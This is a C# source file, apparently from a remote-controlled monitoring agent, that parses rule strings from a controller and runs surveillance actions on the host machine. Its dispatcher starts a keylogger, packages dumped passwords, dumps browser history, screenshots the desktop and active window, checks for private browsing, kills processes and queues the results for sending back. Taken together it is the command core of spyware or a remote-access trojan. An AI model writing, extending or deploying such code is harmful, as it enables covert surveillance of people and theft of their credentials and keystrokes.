using Base62;
using Browser;
using Games;
using System;
using System.Data;
using System.Diagnostics;
using System.Globalization;
using System.Net;
using System.Reflection.Metadata;
using System.Security.Cryptography.X509Certificates;
using System.Text;
using System.Text.RegularExpressions;
using System.Windows.Automation;
using SystemControl;
using UsingProtobuf;
using static System.Net.Mime.MediaTypeNames;
using static System.Runtime.InteropServices.JavaScript.JSType;

namespace NodeManager
{
    public class ReadingRules
    {
        private static List<List<ProtobufMessage>> ListOfListMessages = new List<List<ProtobufMessage>>();
        private static BrowserManager browsermanager = new BrowserManager(ListOfListMessages);
        private static SharedBool KeyLogBool = new SharedBool();
        private static SharedBool AbleToSendKeyLogBool = new SharedBool();
        private static GamesManager gamesManager;

        public static void InitializeGamesManager()
        {
            gamesManager = new GamesManager();
            gamesManager.GameDetectionUpdater();
        }

        public static void readAndExecuteRules(string ruleString, List<ProtobufMessage> ProtobufMessages, string passwordString = "null")
        {
            string rule = betweenStrings(ruleString, "<rule>", "</rule>");
            rule = rule.Replace("\n", "");
            List<ProtobufMessage> messages = new List<ProtobufMessage>();
            ListOfListMessages.Add(messages);


            if (passwordString != "null")
            {
                messages.Add(new ProtobufMessage
                {
                    ProtobufType = "PasswordDumpOutput",
                    ProtobufData = new PasswordDumpOutputt(passwordString).ToByteArray()
                });
                Array.Clear(passwordString.ToCharArray());
            }
            if (rule.Contains("System.StartKeyLog()"))
            {
                KeyLogBool.Value = false;
                Thread t = new Thread(() => KeyLogging.KeyLog(KeyLogBool, AbleToSendKeyLogBool, messages));
                t.Start();
            }
            if (rule.Contains("Games."))
            {
                Thread t = new Thread(InitializeGamesManager);
                t.Start();
            }
            if (rule.Contains("<once>"))
            {
                string once = betweenStrings(ruleString, "<once>", "</once>");
                List<Func<ProtobufMessage>> ActionsForActions = new List<Func<ProtobufMessage>>();
                ActionsChecking(ActionsForActions, once, "once");
                foreach (Func<ProtobufMessage> action in ActionsForActions)
                {
                    messages.Add(action());
                }
            }
            var ifs = Regex.Matches(rule, @"<if>(.*?)</if>");
            foreach (Match iff in ifs)
            {
                IfChecking(iff.Groups[1].Value);
            }
            string temp = Regex.Replace(rule, @"<if>.*?</if>", "", RegexOptions.Singleline);
            var everys = Regex.Matches(temp, @"<every>(.*?)</every>");
            foreach (Match every in everys)
            {
                EveryChecking(every.Groups[1].Value, "", new SharedBool(true));
            }
            Thread MessageSender = new Thread(() => MessageSenderThread(ProtobufMessages));
            MessageSender.Start();
        }

        public static void MessageSenderThread(List<ProtobufMessage> ProtobufMessages)
        {
            while (true)
            {
                for (int i = 0; i < ListOfListMessages.Count; i++)
                {
                    if (ListOfListMessages[i].Count > 0)
                    {
                        Thread.Sleep(100);
                        ProtobufMessages.Add(ListOfListMessages[i][0]);
                        ListOfListMessages[i].RemoveAt(0);

                    }
                }
                Thread.Sleep(500);
            }
        }

        public static string betweenStrings(string text, string start, string end)
        {
            int p1 = text.IndexOf(start) + start.Length;
            int p2 = text.IndexOf(end, p1);

            if (end == "") return (text.Substring(p1));
            else return text.Substring(p1, p2 - p1);
        }
        public static string GetSensitiveString(string str)
        {
            if (str.Contains('"'))
            {
                var base62Converter = new Base62Converter();

                return base62Converter.Decode(betweenStrings(str, '"'.ToString(), '"'.ToString()));
            }
            else
            {
                return "ERROR_DOESNT_CONTAIN_QUOTES";
            }
        }

        public static void ifThread(List<Func<bool>> conditions, List<Func<ProtobufMessage>> actions, SharedBool sharedBool)
        {
            bool ThreadIsRunning = false;
            while (true)
            {
                bool boolean = true;
                for (int i = 0; i < conditions.Count; i++)
                {

                    boolean = boolean && conditions[i]();
                    Thread.Sleep(20);
                }

                sharedBool.Value = boolean;
                Thread.Sleep(30);
                //Console.WriteLine("SharedBool Value: " + sharedBool.Value);
                if (!ThreadIsRunning)
                {
                    ThreadPool.QueueUserWorkItem(new WaitCallback(delegate (object state) { ifActionThread(actions, sharedBool); }), null);
                    ThreadIsRunning = true;
                    Thread.Sleep(100);
                }
            }
        }
        private static void ifActionThread(List<Func<ProtobufMessage>> actions, SharedBool sharedBool)
        {
            List<ProtobufMessage> MessageList = new List<ProtobufMessage>();
            bool isRunned = false;
            ListOfListMessages.Add(MessageList);
            while (true)
            {
                Thread.Sleep(100);
                if (sharedBool.Value && !isRunned)
                {
                    for (int j = 0; j < actions.Count; j++)
                    {
                        ProtobufMessage temp = actions[j]();
                        if (temp.ProtobufData != null)
                            MessageList.Add(temp);
                    }
                    isRunned = true;
                }
                if (!sharedBool.Value)
                    isRunned = false;
            }
        }

        public static ProtobufMessage EveryThread(int seconds, List<Func<ProtobufMessage>> actions, SharedBool sharedBool)
        {
            List<ProtobufMessage> MessageList = new List<ProtobufMessage>();
            ListOfListMessages.Add(MessageList);
            while (sharedBool.Value) // HERE IS THE PROBLEM
            {
                Thread.Sleep(seconds * 1000);
                for (int j = 0; j < actions.Count; j++)
                {
                    MessageList.Add(actions[j]());
                }
            }
            return new ProtobufMessage { ProtobufType = "null", ProtobufData = null };
        }

        // later we are going to make a new classes for those types of functions
        private static bool ClockChecker(string[] argss, string required)
        {
            switch (argss[0])
            {
                case "Hour":
                    int currentHour = DateTime.Now.Hour;
                    int requiredHour = int.Parse(required);
                    return currentHour == requiredHour;
                case "Minute":
                    int currentMinute = DateTime.Now.Minute;
                    int requiredMinute = int.Parse(required);
                    return currentMinute == requiredMinute; ;
                case "Second":
                    int currentSecond = DateTime.Now.Second;
                    int requiredSecond = int.Parse(required);
                    return currentSecond == requiredSecond;
                case "FullTime":
                    string currentTime = DateTime.Now.ToString("HH:mm:ss");
                    return currentTime == required;
                default:
                    Console.WriteLine("Unknown time argument");
                    return false;
            }
        }
        private static void ActionsChecking(List<Func<ProtobufMessage>> ActionsForActions, string ActionString, string Condition)
        {
            string[] actions = ActionString.Split("; ");
            foreach (string action in actions)
            {
                Console.WriteLine(action);
                string[] subactions = action.Split(".");
                string category = subactions[0];
                switch (category)
                {
                    case "Special":
                        ActionsForActions.Add(Special(subactions.Skip(1).ToArray(), Condition));
                        break;
                    case "Browser":
                        List<ProtobufMessage> ListForBrowser = new List<ProtobufMessage>();
                        ListOfListMessages.Add(ListForBrowser);
                        ActionsForActions.Add(Browser(subactions.Skip(1).ToArray(), Condition, browsermanager));
                        break;
                    case "Games":
                        ActionsForActions.Add(Games(subactions.Skip(1).ToArray(), Condition));
                        break;
                    case "System":
                        ActionsForActions.Add(System(subactions.Skip(1).ToArray(), Condition));
                        break;
                }
            }
        }

        public static Func<ProtobufMessage> EveryChecking(string everyString, string AdditionalCondition, SharedBool sharedBool)
        {
            List<Func<ProtobufMessage>> ActionsForActions = new List<Func<ProtobufMessage>>();

            string everySeconds = betweenStrings(everyString, "[", "]");
            int seconds = int.Parse(everySeconds);

            string doEvery = betweenStrings(everyString, "{", "}");
            ActionsChecking(ActionsForActions, doEvery, $"{AdditionalCondition} every[{everySeconds}]");

            return () => EveryThread(seconds, ActionsForActions, sharedBool);
        }

        private static Func<bool> MakeOpposite(Func<bool> original)
        {
            return () => !original();
        }
        public static void IfChecking(string ifString)
        {
            string ConditionsString = betweenStrings(ifString, "[", "]");
            string[] conditions = ConditionsString.Split(" && ");
            SharedBool sharedBool = new SharedBool();
            sharedBool.Value = false;
            List<Func<bool>> ConditionsActions = new List<Func<bool>>();
            List<Func<ProtobufMessage>> ActionsForActions = new List<Func<ProtobufMessage>>();
            foreach (string condition in conditions)
            {
                Console.WriteLine("condition: " + condition);
                if (condition.Contains("=="))
                {
                    string[] varible = condition.Split(" == ");
                    Console.WriteLine(varible[0]);
                    string[] dataArg = varible[0].Split(".");
                    switch (dataArg[0]) // switch for conditions with ==
                    {
                        case "Clock":
                            ConditionsActions.Add(() => ClockChecker(dataArg.Skip(1).ToArray(), varible[1]));
                            break;
                        case "Browser":
                            ConditionsActions.Add(Browser(dataArg.Skip(1).ToArray(), browsermanager, condition));
                            break;
                        default:
                            break;

                    }
                }
                else
                {
                    if (condition.Contains("!="))
                    {
                        string[] varible = condition.Split(" != ");
                        Console.WriteLine(varible[0]);
                        string[] dataArgs = varible[0].Split(".");
                        switch (dataArgs[0]) // switch for conditions with !=
                        {
                            case "Clock":
                                ConditionsActions.Add(MakeOpposite(() => ClockChecker(dataArgs.Skip(1).ToArray(), varible[1])));
                                break;
                            case "Browser":
                                ConditionsActions.Add(MakeOpposite(Browser(dataArgs.Skip(1).ToArray(), browsermanager, condition)));
                                break;
                            default:
                                break;

                        }
                    }
                    else
                    {
                        // without ==
                        string[] dataArg = condition.Split(".");
                        switch (dataArg[0])
                        {
                            case "System":
                                ConditionsActions.Add(System(dataArg.Skip(1).ToArray()));
                                break;
                            case "!System":
                                ConditionsActions.Add(MakeOpposite(System(dataArg.Skip(1).ToArray())));
                                break;
                            case "Browser":
                                ConditionsActions.Add(Browser(dataArg.Skip(1).ToArray()));
                                break;
                            case "!Browser":
                                ConditionsActions.Add(MakeOpposite(Browser(dataArg.Skip(1).ToArray())));
                                break;
                            case "Games":
                                ConditionsActions.Add(Games(dataArg.Skip(1).ToArray()));
                                break;
                            case "!Games":
                                ConditionsActions.Add(MakeOpposite(Games(dataArg.Skip(1).ToArray())));
                                break;
                            default:
                                break;
                        }
                    }
                }
            }
            if (ifString.Contains("<every>"))
            {
                var everys = Regex.Matches(ifString, @"<every>(.*?)</every>");
                foreach (Match every in everys)
                {
                    ActionsForActions.Add(EveryChecking(every.Groups[1].Value, ConditionsString, sharedBool));
                }
                string temp = Regex.Replace(ifString, @"<every>.*?</every>", "", RegexOptions.Singleline);
                string dos1 = betweenStrings(ifString, "{", "}");
                ActionsChecking(ActionsForActions, dos1, ConditionsString);
                Thread Thread1 = new Thread(() => ifThread(ConditionsActions, ActionsForActions, sharedBool));
                Thread1.Start();
            }
            else
            {
                string dos = betweenStrings(ifString, "{", "}");
                ActionsChecking(ActionsForActions, dos, ConditionsString);
                Thread Thread = new Thread(() => ifThread(ConditionsActions, ActionsForActions, sharedBool));
                Thread.Start();
            }
        }
        public static Func<ProtobufMessage> Browser(string[] argss, string Condition, BrowserManager browser)
        { // actions
            string[] temp = argss[0].Split("(");
            string FuncName = temp[0];
            string FuncArg = betweenStrings(argss[0], "(", ")");
            switch (FuncName)
            {
                case "HistoryDump":
                    return () => browser.BrowserHistoryDump(Condition);
            }
            return () => new ProtobufMessage { ProtobufType = "null", ProtobufData = null };
        }

        // Later we can add some system functions here
        public static Func<ProtobufMessage> System(string[] argss, string Condition)
        { // actions
            string[] temp = argss[0].Split("(");
            string FuncName = temp[0];
            string FuncArg = betweenStrings(argss[0], "(", ")");
            switch (FuncName)
            {
                case "StartKeyLog":
                    return () => KeyLogging.LunchKeyLog(KeyLogBool);
                case "StopKeyLog":
                    return () => KeyLogging.StopKeyLog(KeyLogBool);
                case "ScreenShotActiveWindow":
                    return () => ProgramWindow.ScreenShotActiveWindow(Condition);
                case "ScreenShotDesktop":
                    return () => ProgramWindow.ScreenShotDesktop(Condition);
                case "KillProcess":
                    if (FuncArg == "Browsers")
                    {
                        return () => ProcessManagemet.KillProcesses(BrowserManager.GlobalBrowserProgramNames);
                    }
                    else
                    {
                        return () => ProcessManagemet.KillProcess(FuncArg);
                    }
                case "ShowMessage":
                    return () => ProgramWindow.ShowMessageBox(FuncArg);
                case "GetCurrentWorkingProcesses":
                    return () => ProcessManagemet.GetRunningProcessesStatus(FuncArg);

            }
            return () => new ProtobufMessage { ProtobufType = "null", ProtobufData = null };
        }

        public static Func<ProtobufMessage> Games(string[] argss, string condition = "null")
        { // actions
            string[] temp = argss[0].Split("(");
            string FuncName = temp[0];
            string FuncArg = betweenStrings(argss[0], "(", ")");
            switch (FuncName)
            {
                case "KillAll":
                    return () => gamesManager.KillAll();
            }
            return () => new ProtobufMessage { ProtobufType = "null", ProtobufData = null };
        }

        public static Func<bool> System(string[] argss/*, string Condition = "null" no use for this yet*/ )
        { // conditions
            string[] temp = argss[0].Split("(");
            string FuncName = temp[0];
            string FuncArg = betweenStrings(argss[0], "(", ")");
            switch (FuncName)
            {
                case "IsFocused":
                    if (FuncArg == "Browsers")
                    {
                        return BrowserManager.BrowserIsFocused;
                    }
                    return () => ProgramWindow.ProgramIsFocused(FuncArg);
                case "IsWindowOpened":
                    if (FuncArg == "Browsers")
                    {
                        return () => ProgramWindow.ProgramWindowIsOpened(BrowserManager.GlobalBrowserProgramNames);
                    }
                    return () => ProgramWindow.ProgramWindowIsOpened(FuncArg);
                case "IsProcessRunning":
                    if (FuncArg == "Browsers")
                    {
                        return () => ProcessManagemet.IsProcessRunning(BrowserManager.GlobalBrowserProgramNames);
                    }
                    return () => ProcessManagemet.IsProcessRunning(FuncArg);
                default:
                    return () => false;
            }
        }
        public static Func<bool> Browser(string[] argss, BrowserManager browser = null, string Condition = "null")
        { // conditions
            string[] temp = argss[0].Split("(");
            string FuncName = temp[0];
            if (Condition == "null")
            {
                switch (FuncName)
                {
                    case "IsPrivateMode":
                        Console.WriteLine("Browser IsPrivateMode check");
                        return BrowserManager.BrowserIsInPrivateMode;
                    default:
                        return () => false;
                }
            }
            else
            {
                switch (FuncName)
                {
                    case "CurrentSite":
                        if (browser != null)
                        {
                            Console.WriteLine("Browser CurrentSite check");
                            string requiredURL = GetSensitiveString(Condition);
                            return () => browser.CompareBrowserCurrentSite(requiredURL);
                        }
                        return () => false;
                    default:
                        return () => false;
                }
            }
        }

        public static Func<bool> Games(string[] argss)
        { // conditions
            string[] temp = argss[0].Split("(");
            string FuncName = temp[0];
            string FuncArg = betweenStrings(argss[0], "(", ")");
            switch (FuncName)
            {
                case "PlayTime":
                    return () => gamesManager.PlayTime(int.Parse(FuncArg));
                default:
                    return () => false;
            }
        }

        public static Func<ProtobufMessage> Special(string[] argss, string Condition)
        {
            string[] temp = argss[0].Split("(");
            string FuncName = temp[0];
            string FuncArg = betweenStrings(argss[0], "(", ")");
            Console.WriteLine("FuncArg ->" + FuncArg);
            string FullActionName = "Test.";
            switch (FuncName)
            {
                case "SendMessage":
                    FullActionName += "SendMessage";
                    SimpleStringOutputt simpleStringOutputt = new SimpleStringOutputt(new RuleIndicatorr(Condition, FullActionName), FuncArg);
                    ProtobufMessage msg = new ProtobufMessage
                    {
                        ProtobufType = "SimpleStringOutput",
                        ProtobufData = simpleStringOutputt.ToByteArray()
                    };
                    Console.WriteLine(FuncArg);

                    return () => msg;
                default:
                    return () => new ProtobufMessage { ProtobufType = "null", ProtobufData = null };
            }
        }
    }
}